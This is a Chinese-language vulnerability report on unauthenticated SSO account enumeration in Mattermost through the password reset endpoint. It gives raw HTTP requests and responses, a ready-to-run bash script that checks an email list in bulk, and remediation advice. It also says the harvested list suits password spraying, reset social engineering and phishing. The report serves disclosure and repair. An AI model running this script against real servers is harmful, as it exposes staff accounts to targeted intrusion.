# Mattermost 未认证 SSO 账号存在性枚举（password/reset/send oracle）

## 结论
`POST /api/v4/users/password/reset/send` 不需要任何认证，且对两类输入返回可区分的响应：

| 输入 | HTTP | Body |
|---|---|---|
| 存在且绑定 SSO（OIDC/SAML）的账号 | 400 | `{"id":"api.user.send_password_reset.sso.app_error","message":"Unable to reset password for SSO accounts.","status_code":400}` |
| 不存在的邮箱 | 200 | `{"status":"OK"}` |
| 存在但为本地口令账号 | 200 | `{"status":"OK"}` |

即：400 命中 = 邮箱在 Mattermost 存在且走 SSO。是一次零凭据的账号 + 认证方式枚举。

## 原始请求（可直接复制的 HTTP 报文）

基线（不存在邮箱）：
```http
POST /api/v4/users/password/reset/send HTTP/1.1
Host: mm.<domain>
Content-Type: application/json

{"email":"zzznonexist98765@<domain>"}
```
```http
HTTP/1.1 200 OK
{"status":"OK"}
```

阳性样本（SSO 账号）：
```http
POST /api/v4/users/password/reset/send HTTP/1.1
Host: mm.<domain>
Content-Type: application/json

{"email":"<known-staff-1>@<domain>"}
```
```http
HTTP/1.1 400 Bad Request
{"id":"api.user.send_password_reset.sso.app_error","message":"Unable to reset password for SSO accounts.","detailed_error":"","request_id":"<id>","status_code":400}
```

第二例复现（排除偶发）：同一请求体换第二个已知员工邮箱 → 同样 400 + `api.user.send_password_reset.sso.app_error`。

对照组：任一未注册 / 非 SSO 邮箱 → 200 `{"status":"OK"}`。

## 批量脚本
```bash
#!/bin/bash
# usage: ./enum.sh https://mm.<domain> emails.txt
HOST="${1%/}"; LIST="$2"
while read -r e; do
  [ -z "$e" ] && continue
  code=$(curl -s --noproxy '*' -o /tmp/r.json -w '%{http_code}' \
    -X POST "$HOST/api/v4/users/password/reset/send" \
    -H 'Content-Type: application/json' -d "{\"email\":\"$e\"}")
  if [ "$code" = "400" ] && grep -q 'send_password_reset.sso.app_error' /tmp/r.json; then
    echo "SSO_HIT  $e"
  elif [ "$code" = "200" ]; then
    echo "NO_ORACLE $e   (不存在 或 本地口令账号)"
  else
    echo "ANOMALY($code) $e  $(head -c 200 /tmp/r.json)"
  fi
  sleep 1.5
done < "$LIST"
```

## 判据与边界
- 成立判据：同一接口、同一 body 格式，仅 `email` 不同即出现稳定 400(sso.app_error)/200 二分；400 的 error id 明确指向 SSO 账号，不是 WAF 统一拦截。
- 假阴性：本地口令账号与不存在账号同为 200，本 oracle 无法区分，故不直接导致接管。
- 假阳性排查：若出现 HTML/403/429，说明流量落到了 CDN/WAF 或触发了 Mattermost 内建 rate limiter（默认 per-IP 请求限速），不代表账号情况。
- 价值：产出「确认存在的企业邮箱 + 其认证方式=SSO」名单，作为针对 IdP（Okta/Azure AD/Keycloak）的定向口令喷洒、密码重置社工、钓鱼的前置目标清单；也可用于内部资产/组织架构测绘。

## 修复建议
- 把 `send_password_reset` 对「不存在 / 本地账号 / SSO 账号」统一返回同一响应（200 空体），或对未认证调用统一限速+验证码；
- 或让 SSO 账号的该分支不返回特定 error id，仅在内部日志记录。
